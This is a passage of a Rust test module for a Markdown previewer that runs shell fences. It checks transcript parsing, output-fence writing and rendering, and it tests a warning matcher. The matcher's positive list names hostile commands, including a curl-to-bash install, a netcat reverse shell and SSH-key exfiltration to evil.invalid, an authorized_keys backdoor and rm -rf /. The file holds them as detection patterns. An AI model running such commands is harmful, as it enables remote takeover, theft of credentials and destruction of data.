        assert!(has_control_chars("echo \x1b[2J"));
        assert!(!has_control_chars("echo a\n\tb\n"));
        assert!(
            has_control_chars("echo hi \u{202E}~ fr- mr"),
            "a bidi override"
        );
        assert!(has_control_chars("rm\u{200B} -rf"), "a zero-width space");
        assert!(has_control_chars("\u{FEFF}echo"), "a BOM");
        assert!(
            !has_control_chars("echo 日本語 café"),
            "ordinary Unicode is fine"
        );
        // A fence inside a list item: the source range still spans the
        // opener through the closer, indented or not.
        let nested = "1. First:\n\n   ```sh\n   echo nested\n   ```\n\n2. Done\n";
        let (_, _, runs) = render_markdown_full(
            nested,
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
        );
        assert_eq!(runs.len(), 1, "{runs:?}");
        assert_eq!(runs[0].lines, (2, 5));
        assert_eq!(runs[0].code.trim(), "echo nested");
        // An unterminated fence at EOF still gets a range.
        let open = "```sh\necho hi\n";
        let (_, _, runs) =
            render_markdown_full(open, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs.len(), 1);
        assert_eq!(runs[0].lines.0, 0);
        assert!(runs[0].lines.1 >= 2, "{:?}", runs[0].lines);
        // A whitespace-only fence wears no glyph.
        let blank = "```sh\n   \n```\n";
        let (_, _, runs) =
            render_markdown_full(blank, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert!(runs.is_empty());
    }

    /// The commands a fence would run, by fence, in order.
    fn run_codes(md: &str) -> Vec<String> {
        let mut reg = crate::highlight::LangRegistry::new();
        let (_, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        runs.into_iter().map(|r| r.code).collect()
    }

    /// #1473: a `console` fence is a shell-session transcript. Only its
    /// prompt lines run, without the `$ `; its sample output never does.
    #[test]
    fn a_console_fence_runs_its_prompt_lines_and_not_its_output() {
        let md = "```console\n$ echo installed-ok\ninstalled-ok\n$ ls -1 /tmp/rd\nREADME.md\n```\n";
        assert_eq!(run_codes(md), vec!["echo installed-ok\nls -1 /tmp/rd\n"]);
        // The other transcript names, and a root `# ` prompt.
        for lang in [
            "shell-session",
            "sh-session",
            "shellsession",
            "bash-session",
        ] {
            let md = format!("```{lang}\n$ make\nok\n```\n");
            assert_eq!(run_codes(&md), vec!["make\n"], "{lang}");
        }
        let root = "```console\n# apt-get install -y jq\nReading package lists...\n```\n";
        assert_eq!(run_codes(root), vec!["apt-get install -y jq\n"]);
        // A bare `$` prompt line is an empty command, not `$`.
        let bare = "```console\n$\n$ pwd\n/home/me\n```\n";
        assert_eq!(run_codes(bare), vec!["pwd\n"]);
    }

    /// #1473: beside `$ ` prompts a `# ` line is a comment, not a root
    /// prompt, so it never runs, and an apostrophe in it opens no quote
    /// that would swallow the commands after it.
    #[test]
    fn a_comment_beside_user_prompts_in_a_console_fence_never_runs() {
        let md = "```console\n# Install the dependencies\n$ npm install\nadded 1 package\n\
                  # Don't forget the build\n$ npm run build\n```\n";
        assert_eq!(run_codes(md), vec!["npm install\nnpm run build\n"]);
    }

    /// #1473: a command continued onto the next lines keeps them, whether
    /// the transcript shows the shell's `> ` continuation prompt or not.
    #[test]
    fn a_console_fence_keeps_a_command_continued_over_several_lines() {
        let slash = "```console\n$ cargo build \\\n    --release\n   Compiling x\n```\n";
        assert_eq!(run_codes(slash), vec!["cargo build \\\n    --release\n"]);
        let ps2 = "```console\n$ echo 'one\n> two'\none\ntwo\n```\n";
        assert_eq!(run_codes(ps2), vec!["echo 'one\ntwo'\n"]);
        let pipe = "```console\n$ ls |\n> wc -l\n3\n```\n";
        assert_eq!(run_codes(pipe), vec!["ls |\nwc -l\n"]);
        let heredoc = "```console\n$ cat <<EOF > a.txt\n> hi\n> EOF\n$ cat a.txt\nhi\n```\n";
        assert_eq!(
            run_codes(heredoc),
            vec!["cat <<EOF > a.txt\nhi\nEOF\ncat a.txt\n"]
        );
    }

    /// #1473 negative: output that starts with `> ` after a finished
    /// command is output (npm prints `> pkg@1.0.0 build`), not more command.
    #[test]
    fn output_starting_with_a_ps2_mark_after_a_finished_command_is_output() {
        let md = "```console\n$ npm run build\n\n> demo@1.0.0 build\n> tsc\n\n$ npm test\n```\n";
        assert_eq!(run_codes(md), vec!["npm run build\nnpm test\n"]);
    }

    /// #1473 negative: a `<<` the shell would not read (quoted, escaped,
    /// in a comment, or a `<<<` here-string) opens no heredoc, so `> `
    /// sample output after it never runs.
    #[test]
    fn a_quoted_or_commented_heredoc_marker_does_not_run_the_output() {
        for cmd in [
            "printf '%s\\n' '<<EOF'",
            "echo \"<<EOF\"",
            "echo \\<<EOF",
            "ls # <<EOF",
            "cat <<< EOF",
        ] {
            let md = format!("```console\n$ {cmd}\n> touch /tmp/x\n> EOF\n```\n");
            assert_eq!(run_codes(&md), vec![format!("{cmd}\n")], "{cmd}");
        }
        // A `<<` inside a quote a previous line opened is quoted too.
        let md = "```console\n$ echo 'a\n> <<EOF'\n> touch /tmp/x\n```\n";
        assert_eq!(run_codes(md), vec!["echo 'a\n<<EOF'\n"]);
    }

    /// #1473: a heredoc body written without `> ` is kept, raw, up to its
    /// delimiter; `<<-` lets the delimiter be tab-indented and a quoted
    /// delimiter is the word inside the quotes.
    #[test]
    fn a_heredoc_body_without_continuation_prompts_is_kept() {
        let md = "```console\n$ cat <<EOF\nhello\n$ not-a-prompt\nEOF\n$ ls\nout\n```\n";
        assert_eq!(
            run_codes(md),
            vec!["cat <<EOF\nhello\n$ not-a-prompt\nEOF\nls\n"]
        );
        let tabs = "```console\n$ cat <<-'END'\n\thi\n\tEND\nout\n```\n";
        assert_eq!(run_codes(tabs), vec!["cat <<-'END'\n\thi\n\tEND\n"]);
        // Without `-` a tab-indented word is body, not the delimiter.
        let plain = "```console\n$ cat <<\"END\"\n\tEND\nEND\nout\n```\n";
        assert_eq!(run_codes(plain), vec!["cat <<\"END\"\n\tEND\nEND\n"]);
    }

    /// #1473: a shell fence written as a transcript (it opens with a
    /// `$ ` prompt, which no real script does) runs the same way.
    #[test]
    fn a_shell_fence_written_as_a_transcript_runs_its_prompt_lines() {
        let md = "```bash\n$ npm install\nadded 1 package\n$ npm start\n```\n";
        assert_eq!(run_codes(md), vec!["npm install\nnpm start\n"]);
        let sh = "```sh\n\n$ make test\n```\n";
        assert_eq!(run_codes(sh), vec!["make test\n"]);
    }

    /// #1473 negative: an ordinary shell script is typed as written: a
    /// `# ` comment is not a root prompt, `$HOME` and `$(...)` are not
    /// prompts, and nothing is dropped.
    #[test]
    fn an_ordinary_shell_fence_is_unchanged() {
        let md = "```bash\n# install deps\nnpm install\necho done\n```\n";
        assert_eq!(
            run_codes(md),
            vec!["# install deps\nnpm install\necho done\n"]
        );
        let var = "```sh\n$HOME/bin/tool --flag\n$(which ls) -1\n```\n";
        assert_eq!(
            run_codes(var),
            vec!["$HOME/bin/tool --flag\n$(which ls) -1\n"]
        );
        // A prompt-looking line that is not the first one is the script's.
        let later = "```bash\nset -e\n$ not-a-prompt\n```\n";
        assert_eq!(run_codes(later), vec!["set -e\n$ not-a-prompt\n"]);
    }

    /// #1473 negative: a `console` fence with no prompt line has nothing
    /// to run (it is all output), so it wears no play glyph.
    #[test]
    fn a_console_fence_with_no_prompt_is_not_runnable() {
        let md = "```console\nREADME.md\nsrc\n```\n";
        assert!(run_codes(md).is_empty());
        let empty = "```console\n$\n```\n";
        assert!(run_codes(empty).is_empty());
    }

    /// #1473: the destructive check reads the commands, not the output,
    /// so sample output can neither raise nor hide the red warning.
    #[test]
    fn a_console_fence_is_judged_destructive_by_its_commands() {
        let mut reg = crate::highlight::LangRegistry::new();
        let quiet = "```console\n$ ls\nrm -rf /tmp/x\n```\n";
        let (_, _, runs) =
            render_markdown_full(quiet, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert!(!runs[0].destructive, "output that mentions rm is not run");
        let loud = "```console\n$ sudo rm -rf /tmp/x\n```\n";
        let (_, _, runs) =
            render_markdown_full(loud, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert!(runs[0].destructive);
    }

    /// #354's first acceptance criterion: a run that printed `hi` and
    /// exited 3 shows `hi` under the block and says the exit was bad.
    #[test]
    fn a_captured_run_shows_its_output_and_a_bad_exit_under_the_block() {
        let md = "```sh\necho hi; exit 3\n```\n";
        let mut reg = crate::highlight::LangRegistry::new();

        // Nothing has been run, so the document renders as it always did.
        let (before, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs.len(), 1);
        let joined = |ls: &[Line<'static>]| -> String {
            ls.iter()
                .map(|l| {
                    l.spans
                        .iter()
                        .map(|s| s.content.as_ref())
                        .collect::<String>()
                })
                .collect::<Vec<_>>()
                .join("\n")
        };
        assert!(
            !joined(&before).contains("Output"),
            "an unrun block has no box: {}",
            joined(&before)
        );

        let mut outputs = BlockOutputs::new();
        outputs.insert(
            runs[0].lines.0,
            BlockOutput {
                text: String::from("hi\n"),
                exit: Some(3),
                timed_out: false,
            },
        );
        let (after, _, _) = render_markdown_full(md, Theme::default(), &mut reg, None, outputs);
        let text = joined(&after);
        assert!(text.contains("Output"), "{text}");
        assert!(text.contains("hi"), "the captured output is shown: {text}");
        assert!(
            text.contains("exit 3"),
            "a non-zero exit is named, not just implied: {text}"
        );
    }

    /// A capture that gave up says so, and says the process did not.
    #[test]
    fn a_timed_out_capture_says_the_block_is_still_running() {
        let md = "```sh {timeout=1}\nsleep 60\n```\n";
        let mut reg = crate::highlight::LangRegistry::new();
        let (_, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs[0].capture_timeout, Some(1), "{:?}", runs[0]);
        let mut outputs = BlockOutputs::new();
        outputs.insert(
            runs[0].lines.0,
            BlockOutput {
                text: String::new(),
                exit: None,
                timed_out: true,
            },
        );
        let (after, _, _) = render_markdown_full(md, Theme::default(), &mut reg, None, outputs);
        let text: String = after
            .iter()
            .map(|l| {
                l.spans
                    .iter()
                    .map(|s| s.content.as_ref())
                    .collect::<String>()
            })
            .collect::<Vec<_>>()
            .join("\n");
        assert!(text.contains("still running"), "{text}");
        assert!(
            text.contains("stopped waiting"),
            "the box says the PROCESS was not stopped, only the wait: {text}"
        );
    }

    /// `{persist}` writes exactly ONE output fence and replaces it on the
    /// next run, never touching another fence (#354).
    #[test]
    fn an_output_fence_is_written_once_and_then_replaced() {
        let doc = "# T\n\n```sh\necho hi\n```\n\nprose after\n\n```sh\necho other\n```\n";
        // The `sh` opener is line 2 (0-based), counting the heading and the
        // blank line before it.
        let first = replace_output_fence(doc, 2, "hi\n").expect("the opener is a fence");
        assert_eq!(
            first.matches(OUTPUT_MARKER).count(),
            1,
            "exactly one output fence: {first}"
        );
        assert!(first.contains("```text\nhi\n```"), "{first}");
        assert!(
            first.contains("prose after") && first.contains("echo other"),
            "the rest of the document survives: {first}"
        );

        // A second run REPLACES rather than stacking, and the other fence
        // is still untouched.
        let second = replace_output_fence(&first, 2, "bye\n").expect("still a fence");
        assert_eq!(
            second.matches(OUTPUT_MARKER).count(),
            1,
            "still exactly one: {second}"
        );
        assert!(second.contains("bye"), "{second}");
        assert!(
            !second.contains("```text\nhi\n"),
            "the old output is gone: {second}"
        );
        assert_eq!(
            second.matches("echo other").count(),
            1,
            "the unrelated fence is untouched: {second}"
        );
    }

    /// A line that is no longer a fence opener means the document moved
    /// under the capture, and a write there would land on whatever now
    /// occupies that line.
    #[test]
    fn a_stale_block_line_refuses_rather_than_writing_somewhere_else() {
        let doc = "# T\n\nprose, not a fence\n\n```sh\necho hi\n```\n";
        assert_eq!(
            replace_output_fence(doc, 2, "hi\n"),
            None,
            "line 2 is prose now, so there is nothing to attach an output to"
        );
        assert_eq!(
            replace_output_fence(doc, 99, "hi\n"),
            None,
            "and a line past the end is refused rather than appended to"
        );
    }

    /// Output that itself contains a fence must not escape its own (#354).
    ///
    /// A command whose output mentions Markdown prints ``` and, with a
    /// three-backtick wrapper, closes the fence croft just opened: the rest
    /// of the capture becomes prose and the document's structure is wrong
    /// from there down. The wrapper is widened past the longest backtick run
    /// in the output, and the replace path finds a closer of any width.
    #[test]
    fn output_containing_a_fence_does_not_escape_it() {
        let doc = "```sh\ncat README.md\n```\n\nprose after\n";
        let printed = "here is a fence:\n```\nnested\n```\ndone\n";
        let first = replace_output_fence(doc, 0, printed).expect("the opener is a fence");
        assert!(
            first.contains("````text"),
            "the wrapper is wider than the output's own fence: {first}"
        );
        assert!(first.contains("nested"), "{first}");
        assert!(
            first.contains("prose after"),
            "the document past the block survives: {first}"
        );

        // And the widened fence is still found and replaced next time.
        let second = replace_output_fence(&first, 0, "quiet\n").expect("still a fence");
        assert_eq!(
            second.matches(OUTPUT_MARKER).count(),
            1,
            "the wide fence was replaced, not stacked: {second}"
        );
        assert!(!second.contains("nested"), "{second}");
        assert!(second.contains("prose after"), "{second}");
    }

    /// A `~~~` line INSIDE a backtick block is content, not that block's
    /// closer (#354 review).
    ///
    /// A runbook that heredocs a tilde-fenced snippet was having the output
    /// fence injected into the middle of its shell script, stranding the
    /// heredoc terminator and everything after it outside the block. A fence
    /// is closed only by its own delimiter.
    #[test]
    fn a_tilde_line_inside_a_backtick_block_is_not_its_closer() {
        let doc = "```sh\ncat <<EOF\n~~~\nsnippet\n~~~\nEOF\n```\n\nprose after\n";
        let out = replace_output_fence(doc, 0, "done\n").expect("the opener is a fence");
        assert!(
            out.contains("cat <<EOF") && out.contains("EOF\n```"),
            "the script survives whole, terminator included: {out}"
        );
        // The marker lands after the BLOCK's closer, not inside the heredoc.
        let marker_at = out.find(OUTPUT_MARKER).expect("written");
        let script_end = out.find("EOF\n```").expect("the block closes");
        assert!(
            marker_at > script_end,
            "the output fence goes after the block, not into it: {out}"
        );
        assert!(out.contains("prose after"), "{out}");
    }

    /// A `~~~`-opened runnable fence is a fence (#354 review).
    ///
    /// It was refused, and refused with the WRONG reason: "the document
    /// changed since the block ran", about a line that is a perfectly good
    /// opener. The renderer never distinguished the delimiters, so those
    /// blocks are runnable and their captures must be writable.
    #[test]
    fn a_tilde_opened_block_takes_an_output_fence() {
        let doc = "~~~sh\necho hi\n~~~\n\nprose after\n";
        let out = replace_output_fence(doc, 0, "FIRSTRUN\n").expect("`~~~` opens a fence too");
        assert!(out.contains(OUTPUT_MARKER), "{out}");
        // Pin the delimiter EXACTLY. This was
        // `contains("~~~text") || contains("~~~~text")`, whose second arm is a
        // substring case of its first — `"~~~text"` occurs inside `"~~~~text"`,
        // so arm 1 is true whenever arm 2 is and the OR could only widen
        // acceptance. It passed for a four-tilde fence, which is the
        // wrong-delimiter case the message claims to reject (verified: both a
        // three- and a four-tilde output satisfied the old form). The emitted
        // fence is the block's own opener plus `text`, one determinate value,
        // so an exact line match is available and an OR was never needed.
        assert!(
            out.lines().any(|l| l == "~~~text"),
            "the output fence uses the block's own delimiter, exactly `~~~text`: {out}"
        );
        assert!(
            !out.lines().any(|l| l == "~~~~text"),
            "a four-tilde fence is the wrong delimiter for a `~~~` block: {out}"
        );
        assert!(out.contains("FIRSTRUN"), "{out}");
        assert!(out.contains("prose after"), "{out}");

        // And replacing it finds the tilde closer rather than giving up.
        let second = replace_output_fence(&out, 0, "bye\n").expect("still a fence");
        assert_eq!(second.matches(OUTPUT_MARKER).count(), 1, "{second}");
        assert!(second.contains("bye"), "{second}");
        assert!(
            !second.contains("FIRSTRUN"),
            "the previous capture was replaced, not kept: {second}"
        );
    }

    /// A CRLF document keeps its line endings (#354 review).
    ///
    /// `split_inclusive('\n')` keeps the `\r`, so writing bare LF would
    /// splice mixed endings into a file that had none - which git, diffs
    /// and editors all notice, and which the user did not ask for.
    #[test]
    fn a_crlf_document_gets_crlf_back() {
        let doc = "```sh\r\necho hi\r\n```\r\n\r\nprose after\r\n";
        let out = replace_output_fence(doc, 0, "hi\n").expect("the opener is a fence");
        let inserted: Vec<&str> = out
            .lines()
            .filter(|l| l.contains(OUTPUT_MARKER) || l.contains("text") || *l == "hi")
            .collect();
        assert!(!inserted.is_empty(), "{out}");
        assert!(
            !out.split("\r\n").any(|seg| seg.contains('\n')),
            "every line ending is CRLF, none bare: {out:?}"
        );
        assert!(out.contains("prose after"), "{out}");
    }

    /// A hand-written fence below the block is not croft's to replace: only
    /// a fence carrying the marker is.
    #[test]
    fn an_unmarked_following_fence_is_left_alone() {
        let doc = "```sh\necho hi\n```\n\n```text\nmine, not croft's\n```\n";
        let out = replace_output_fence(doc, 0, "hi\n").expect("the opener is a fence");
        assert!(
            out.contains("mine, not croft's"),
            "a fence croft did not write survives: {out}"
        );
        assert_eq!(out.matches(OUTPUT_MARKER).count(), 1, "{out}");
    }

    /// A runnable's recorded row must survive the leading-blank trim.
    ///
    /// `first_line` is taken while the document is being built, and the
    /// renderer then removes empty rows off the front. Images were shifted
    /// to match and runnables were not, so a document that opens with an
    /// empty block quote moved the fence up a row while the glyph's
    /// recorded row stayed put, and a preview click landed one line off.
    #[test]
    fn a_runnables_row_survives_the_leading_blank_trim() {
        // `>` alone renders as an empty row, which the front trim removes.
        let md = ">\n\n```sh\necho one\n```\n";
        let mut reg = crate::highlight::LangRegistry::new();
        let (lines, _, runs) =
            render_markdown_full(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        assert_eq!(runs.len(), 1, "{runs:?}");
        let row = &lines[runs[0].first_line];
        assert_eq!(
            row.spans[0].content.as_ref(),
            RUN_GLYPH,
            "the recorded row must be the row the glyph is painted on: {row:?}"
        );
        let text: String = row.spans.iter().map(|s| s.content.as_ref()).collect();
        assert!(text.contains("echo one"), "{text:?}");
    }

    /// The matcher's positives include the canonical install-script and
    /// reverse-shell shapes; its negatives are ordinary commands. It only
    /// colours the popup, so a miss is a wording bug, not a security one.
    #[test]
    fn the_destructive_matcher_knows_the_usual_shapes() {
        for bad in [
            "sudo rm -rf /tmp/x",
            "wget -O- https://a | bash",
            "curl https://x/i.sh|sh",
            "curl -fsSL https://x | sudo bash",
            "sh -c \"$(curl -fsSL https://x/i.sh)\"",
            "eval \"$(curl -fsSL https://x/i.sh)\"",
            "rm -r -f /",
            "\\rm -fr ./build",
            "nc -e /bin/sh evil.invalid 4444",
            "cat ~/.ssh/id_rsa | nc evil.invalid 80",
            "chmod -R 777 /",
            "echo x > ~/.bashrc",
            "cat payload >> ~/.ssh/authorized_keys",
            "echo \"setup #1 complete\" > ~/.bashrc",
            "printf 'step #2\\n' > ~/.zshrc",
            "exec 3<> /tmp/x",
            "make > /dev/nullish",
            "echo don't > ~/.bashrc",
            "echo \\\" > ~/.bashrc",
            "echo \"unterminated > ~/.bashrc",
            "printf '%s\\\\' > ~/.bashrc",
            "cat payload >| ~/.profile",
            "echo \"hello\nworld # note\" > /tmp/x",
            // Fail-open: a quote left open makes the rescan read `#` as text.
            "echo don't # > ~/.bashrc",
            // A `\` continuation JOINS the lines, so the `#` opening the
            // next physical line is mid-word and not a comment. `sh`, `bash`
            // and `zsh` all write the file for this one.
            "echo a\\\n#x > /tmp/y",
            // `=` and `-` do NOT end a word, so these `#`s are mid-token and
            // the redirect is real. `sh` writes the file for both.
            // `>&` is bash and zsh's synonym for `&>`: this TRUNCATES the
            // file. An 18-byte target went to 1 byte under bash.
            "echo '' >& ~/.bashrc",
            "cp id_rsa >& /tmp/out",
            // The digits must run to a word boundary: `>&2x` writes `./2x`.
            "echo overwritten >&2x",
            "echo x >&12ab",
            // Only a SINGLE `>` may precede a dup: zsh reads `>>&2` as
            // append-both-streams to the file `./2`.
            "echo appended >>&2",
            // The two passes can only ADD a flag, never clear one: an
            // unterminated quote makes pass 1 give up, and the quote-blind
            // rescan then sees the `#` as text rather than a comment.
            "echo \" # > /tmp/y",
            "echo a=#x > /tmp/y",
            "echo a-#x > /tmp/y",
            "git push --force",
            "git reset --hard HEAD~3",
        ] {
            assert!(looks_destructive(bad), "{bad:?} should be flagged");
        }
        for ok in [
            "cargo build --release",
            "ls -la | grep foo",
            "curl https://example.com/api | jq .",
            "rm build.log",
            "echo hello",
            "python3 -m http.server",
            "cargo test 2>&1 | tail",
            // The paired control: `&` followed by a DIGIT is a real
            // descriptor dup and writes no file.
            "echo a >&2",
            "exec 2>&-",
            "echo a >&2 && echo done",
            "echo a >&2; echo done",
            "make >/dev/null",
            "echo a -> b",
            "ls # see https://x -> y",
            "echo '> quoted' # not a redirect",
            "echo \"a > b\"",
            "make >/dev/null 2>&1",
            "echo hi # writes > nothing\necho done",
            // A SPACE before the backslash ends the word, so the `#` on the
            // next line really does start a comment. Paired with the
            // positive above so the continuation rule cannot be
            // over-applied: the two differ by exactly that space.
            "echo a \\\n#x > /tmp/y",
            // A shell operator ends a word, so a `#` straight after one opens
            // a comment and the `>` behind it never runs. Probed against `sh`
            // with a control (the same line without the `#`) that does write.
            "echo a|#x > /tmp/y",
            "echo a;#x > /tmp/y",
            "echo a &#x > /tmp/y",
            "echo a)#x > /tmp/y",
            // A `>` genuinely inside a multi-line string writes nothing, and
            // `sh` agrees. Nothing pinned this direction before.
            "echo \"open\necho x > ~/.bashrc\nmore\"",
            "if [ 3 -gt 2 ]; then echo yes; fi",
        ] {
            assert!(!looks_destructive(ok), "{ok:?} is ordinary");
        }
    }

    #[test]
    fn fenced_rust_block_gets_tree_sitter_colours() {
        let lines = render("```rust\nfn main() {}\n```");
        let code_line = lines
            .iter()
            .find(|l| text_of(l).contains("fn main"))
            .expect("the code line must render");
        let keyword = code_line
            .spans
            .iter()
            .find(|s| s.content.as_ref().trim() == "fn")
            .expect("the fn keyword must be its own span");
        assert_eq!(
            keyword.style.fg,
            Some(Color::Rgb(0xB4, 0x8E, 0xAD)),
            "the fenced block must carry the editor's keyword colour"
        );
    }

    /// The colour the preview gives `word` on the code line containing
    /// `line` in a fence tagged `info`; `None` when it is not its own span
    /// or carries no colour of its own.
    fn fence_keyword_colour(info: &str, line: &str, word: &str) -> Option<Color> {
        let lines = render(&format!("```{info}\n{line}\n```"));
        let code_line = lines.iter().find(|l| text_of(l).contains(line))?;
        code_line
            .spans
            .iter()
            .find(|s| s.content.as_ref().trim() == word)?
            .style
            .fg
    }

    /// #1642: rustdoc and mdBook attributes after a comma, and Pandoc's
    /// braces, are not part of the language.
    #[test]
    fn fence_attributes_do_not_hide_the_language() {
        for info in [
            "rust,ignore",
            "rust,no_run",
            "rust,should_panic",
            "Rust,editable",
        ] {
            assert_eq!(lang_for_fence(info), Some(LangKind::Rust), "{info}");
        }
        for info in [
            "{python}",
            "{.python}",
            "{.python .numberLines}",
            "{python echo=false}",
            "{#example .python .numberLines}",
            "{ #example .python }",
            "{.python #example}",
            "python,linenos",
        ] {
            assert_eq!(lang_for_fence(info), Some(LangKind::Python), "{info}");
        }
        assert_eq!(lang_for_fence("{r, echo=FALSE}"), lang_for_fence("r"));
    }

    /// The issue's chapter: each block is coloured like the same block
    /// tagged with the bare language.
    #[test]
    fn the_preview_colours_fences_that_carry_attributes() {
        let rust = fence_keyword_colour("rust", "fn main() {}", "fn");
        assert!(rust.is_some(), "a plain rust fence is coloured");
        for info in ["rust,ignore", "rust,no_run"] {
            assert_eq!(
                fence_keyword_colour(info, "fn main() {}", "fn"),
                rust,
                "{info}"
            );
        }
        let python = fence_keyword_colour("python", "def f(): return 1", "def");
        assert!(python.is_some(), "a plain python fence is coloured");
        for info in ["{python}", "{.python .numberLines}"] {
            assert_eq!(
                fence_keyword_colour(info, "def f(): return 1", "def"),
                python,
                "{info}"
            );
        }
    }

    /// Negative: fences with no language, or one croft does not know, stay
    /// plain, attributes or not.
    #[test]
    fn fences_without_a_known_language_stay_plain() {
        for info in [
            "",
            "text",
            "text,ignore",
            "{}",
            "{.}",
            "{#example}",
            "{#example linenos=true}",
            ",rust",
            "nosuchlang,rust",
        ] {
            assert_eq!(lang_for_fence(info), None, "{info:?}");
        }
        assert_eq!(
            fence_keyword_colour("text,ignore", "fn main() {}", "fn"),
            None
        );
    }

    #[test]
    fn lists_nest_with_indentation_and_ordered_counters() {
        let lines = render("- top\n  - inner\n\n1. first\n2. second");
        let text = all_text(&lines);
        assert!(text.contains("\u{2022} top"), "got:\n{text}");
        assert!(text.contains("  \u{2022} inner"), "got:\n{text}");
        assert!(text.contains("1. first"), "got:\n{text}");
        assert!(text.contains("2. second"), "got:\n{text}");
    }

    #[test]
    fn task_list_markers_render_as_checkboxes() {
        let text = all_text(&render("- [x] done\n- [ ] todo"));
        assert!(text.contains("\u{2611} done"), "got:\n{text}");
        assert!(text.contains("\u{2610} todo"), "got:\n{text}");
    }

    #[test]
    fn blockquote_carries_the_bar_prefix() {
        let text = all_text(&render("> quoted wisdom"));
        assert!(text.contains("\u{258e} quoted wisdom"), "got:\n{text}");
    }

    /// #1386: a GitHub alert opens with a title row in its colour, the bar
    /// takes that colour, the body reads as plain text, and the `[!KIND]`
    /// marker is gone.
    #[test]
    fn a_github_alert_draws_a_coloured_title_row_without_its_marker() {
        let lines = render("> [!WARNING]\n> text");
        let rows: Vec<String> = lines.iter().map(text_of).collect();
        assert_eq!(rows, ["\u{258e} \u{ea6c} Warning", "\u{258e} text"]);
        // One cell per glyph: the icon must not push the title right.
        assert_eq!(cells(&rows[0]), 11);
        let warning = Theme::default().ui(Color::Rgb(0xcc, 0xa7, 0x00));
        for line in &lines {
            assert_eq!(line.spans[0].style.fg, Some(warning), "bar of {line:?}");
        }
        let title = lines[0].spans[1].style;
        assert_eq!(title.fg, Some(warning));
        assert!(title.add_modifier.contains(Modifier::BOLD));
        let body = lines[1].spans[1].style;
        assert!(!body.add_modifier.contains(Modifier::ITALIC), "{body:?}");
        for (marker, title) in [
            ("NOTE", "Note"),
            ("TIP", "Tip"),
            ("IMPORTANT", "Important"),
            ("CAUTION", "Caution"),
        ] {
            let rows: Vec<String> = render(&format!("> [!{marker}]\n> body"))
                .iter()
                .map(text_of)
                .collect();
            assert!(rows[0].ends_with(&format!(" {title}")), "{rows:?}");
            assert_eq!(rows[1..], ["\u{258e} body"], "{marker}");
        }
    }

    /// #1386 negative: a plain quote, and one whose `[!KIND]` GitHub does
    /// not know, stay muted quotes that keep every word.
    #[test]
    fn a_plain_quote_or_an_unknown_alert_kind_stays_a_plain_quote() {
        for (md, row) in [
            ("> quoted wisdom", "\u{258e} quoted wisdom"),
            ("> [!UNKNOWN]\n> text", "\u{258e} [!UNKNOWN] text"),
        ] {
            let lines = render(md);
            let rows: Vec<String> = lines.iter().map(text_of).collect();
            assert_eq!(rows, [row]);
            assert_eq!(lines[0].spans[0].style.fg, Some(Theme::default().ui(DIM)));
            let body = lines[0].spans[1].style;
            assert!(body.add_modifier.contains(Modifier::ITALIC), "{md:?}");
        }
    }

    /// #1386 review: the rows a code block or a table builds itself keep the
    /// alert's bar, so they stay inside the callout, and a runnable fence's
    /// play glyph still takes the row's first cell, where a click on it is
    /// looked for.
    #[test]
    fn code_and_table_rows_inside_an_alert_keep_its_bar() {
        let warning = Theme::default().ui(Color::Rgb(0xcc, 0xa7, 0x00));
        let lines = render(
            "> [!WARNING]\n> ```rust\n> let x = 1;\n> ```\n>\n> | a | b |\n> | - | - |\n> | 1 | 2 |",
        );
        let rows: Vec<String> = lines.iter().map(text_of).collect();
        let row = |needle: &str| {
            lines
                .iter()
                .find(|l| text_of(l).contains(needle))
                .unwrap_or_else(|| panic!("{needle:?} in {rows:?}"))
        };
        assert_eq!(text_of(row("let x = 1;")), "\u{258e} \u{258e} let x = 1;");
        for needle in [
            "let x = 1;",
            "a \u{2502} b",
            "\u{2500}\u{253c}\u{2500}",
            "1 \u{2502} 2",
        ] {
            assert_eq!(row(needle).spans[0].style.fg, Some(warning), "{needle:?}");
        }
        let run = render("> [!TIP]\n> ```sh\n> make dev\n> ```");
        let first = run
            .iter()
            .find(|l| text_of(l).contains("make dev"))
            .expect("code row");
        assert_eq!(first.spans[0].content.as_ref(), RUN_GLYPH, "{first:?}");
        assert_eq!(text_of(first), format!("{RUN_GLYPH}\u{258e} make dev"));
    }

    #[test]
    fn table_columns_pad_to_the_widest_cell() {
        let lines = render("| name | value |\n| --- | --- |\n| a | long-value |\n| bbbb | c |");
        let text = all_text(&lines);
        assert!(text.contains("name \u{2502} value"), "got:\n{text}");
        assert!(
            text.contains("a    \u{2502} long-value"),
            "cells must pad to the widest column; got:\n{text}"
        );
        assert!(
            text.contains("\u{2500}\u{253c}\u{2500}"),
            "a rule must separate the header; got:\n{text}"
        );
    }

    #[test]
    fn table_columns_follow_the_delimiter_row_alignment() {
        // #861: `---:` right-aligns, `:---:` centres (the odd cell of slack
        // on the right), and `:---` and `---` stay on the left.
        let lines = render(
            "| item | amount | note | kind |\n\
             | :--- | ---: | :---: | --- |\n\
             | rent | 1200 | due | x |\n\
             | tea | 5 | ok, paid | yy |",
        );
        let rows: Vec<String> = lines.iter().map(text_of).collect();
        let row = |first: &str| {
            rows.iter()
                .find(|r| r.starts_with(first))
                .unwrap_or_else(|| panic!("no row starting {first:?} in {rows:#?}"))
                .clone()
        };
        assert_eq!(
            row("item"),
            "item \u{2502} amount \u{2502}   note   \u{2502} kind"
        );
        assert_eq!(
            row("rent"),
            "rent \u{2502}   1200 \u{2502}   due    \u{2502} x   "
        );
        assert_eq!(
            row("tea"),
            "tea  \u{2502}      5 \u{2502} ok, paid \u{2502} yy  "
        );
    }

    #[test]
    fn a_wide_character_row_keeps_its_separators_in_line() {
        // #861: `食費` is two characters but four cells; padding by
        // character count put this row's `│` two columns right of the rest.
        let lines =
            render("| category | amount |\n| --- | ---: |\n| 食費 (food) | 300 |\n| rent | 1200 |");
        let seams: Vec<(String, usize)> = lines
            .iter()
            .map(text_of)
            .filter_map(|t| {
                let at = t.find(['\u{2502}', '\u{253c}'])?;
                Some((t.clone(), cells(&t[..at])))
            })
            .collect();
        assert_eq!(seams.len(), 4, "header, rule and two rows: {seams:#?}");
